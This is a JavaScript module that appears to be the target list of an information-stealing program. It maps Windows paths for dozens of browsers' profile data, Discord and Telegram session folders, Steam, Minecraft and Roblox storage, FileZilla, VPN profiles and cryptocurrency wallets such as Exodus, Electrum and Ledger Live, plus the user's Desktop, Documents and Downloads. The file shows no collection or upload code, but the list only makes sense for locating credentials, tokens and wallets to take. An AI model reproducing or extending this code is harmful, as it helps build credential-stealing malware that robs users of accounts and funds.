import os from "os";
import path from "path";

const L = process.env.LOCALAPPDATA;
const A = process.env.APPDATA;

const CHROMIUM = {
  Chrome: [path.join(L, "Google", "Chrome", "User Data")],
  "Chrome Beta": [path.join(L, "Google", "Chrome Beta", "User Data")],
  "Chrome Dev": [path.join(L, "Google", "Chrome Dev", "User Data")],
  "Chrome SxS": [path.join(L, "Google", "Chrome SxS", "User Data")],
  Edge: [path.join(L, "Microsoft", "Edge", "User Data")],
  Brave: [path.join(L, "BraveSoftware", "Brave-Browser", "User Data")],
  Vivaldi: [path.join(L, "Vivaldi", "User Data")],
  Chromium: [path.join(L, "Chromium", "User Data")],
  Yandex: [path.join(L, "Yandex", "YandexBrowser", "User Data")],
  Opera: [path.join(A, "Opera Software", "Opera Stable")],
  "Opera GX": [path.join(A, "Opera Software", "Opera GX Stable")],
  "Opera Crypto": [path.join(A, "Opera Software", "Opera Crypto Stable")],
  Iridium: [path.join(L, "Iridium", "User Data")],
  "SRWare Iron": [path.join(L, "SRWare", "Iron", "User Data")],
  "Comodo Dragon": [path.join(L, "Comodo", "Dragon", "User Data")],
  "360 Browser": [path.join(L, "360Chrome", "Chrome", "User Data")],
  CocCoc: [path.join(L, "CocCoc", "Browser", "User Data")],
  "Epic Privacy": [path.join(L, "Epic Privacy Browser", "User Data")],
  "Avast Secure": [path.join(L, "AVAST Software", "Browser", "User Data")],
  "AVG Secure": [path.join(L, "AVG", "Browser", "User Data")]
};

const FIREFOX = {
  Firefox: [path.join(A, "Mozilla", "Firefox")],
  "Firefox ESR": [path.join(A, "Mozilla", "Firefox ESR")],
  Waterfox: [path.join(A, "Waterfox")],
  "Waterfox Classic": [path.join(A, "Waterfox Classic")],
  LibreWolf: [path.join(A, "librewolf")],
  PaleMoon: [path.join(A, "Moonchild Productions", "Pale Moon")],
  SeaMonkey: [path.join(A, "Mozilla", "SeaMonkey")],
  Thunderbird: [path.join(A, "Thunderbird")]
};

export const EXTRA_PATHS = {
  discord: [
    path.join(A, "discord"),
    path.join(A, "discordcanary"),
    path.join(A, "discordptb"),
    path.join(A, "Lightcord")
  ],
  telegram: [path.join(A, "Telegram Desktop", "tdata")],
  steam: [
    "C:\\Program Files (x86)\\Steam\\config",
    "C:\\Program Files\\Steam\\config"
  ],
  minecraft: [
    path.join(A, ".minecraft"),
    path.join(A, "PrismLauncher"),
    path.join(A, ".tlauncher")
  ],
  roblox: [path.join(L, "Roblox", "LocalStorage")],
  filezilla: [path.join(A, "FileZilla")],
  vpn: [
    path.join(A, "OpenVPN Connect", "profiles"),
    path.join(A, "ProtonVPN"),
    path.join(L, "NordVPN")
  ],
  wallets: [
    path.join(A, "Exodus"),
    path.join(A, "Electrum", "wallets"),
    path.join(A, "Atomic", "Local Storage"),
    path.join(A, "Coinomi"),
    path.join(A, "Ledger Live"),
    path.join(A, "Binance"),
    path.join(A, "Guarda"),
    path.join(A, "Jaxx Liberty")
  ]
};

export function chromiumBases() {
  return Object.entries(CHROMIUM).flatMap(([name, dirs]) => dirs.map((d) => ({ name, dir: d })));
}

export function firefoxBases() {
  return Object.entries(FIREFOX).flatMap(([name, dirs]) => dirs.map((d) => ({ name, dir: d })));
}

export function userDataDirs() {
  return [
    path.join(os.homedir(), "Desktop"),
    path.join(os.homedir(), "Documents"),
    path.join(os.homedir(), "Downloads")
  ];
}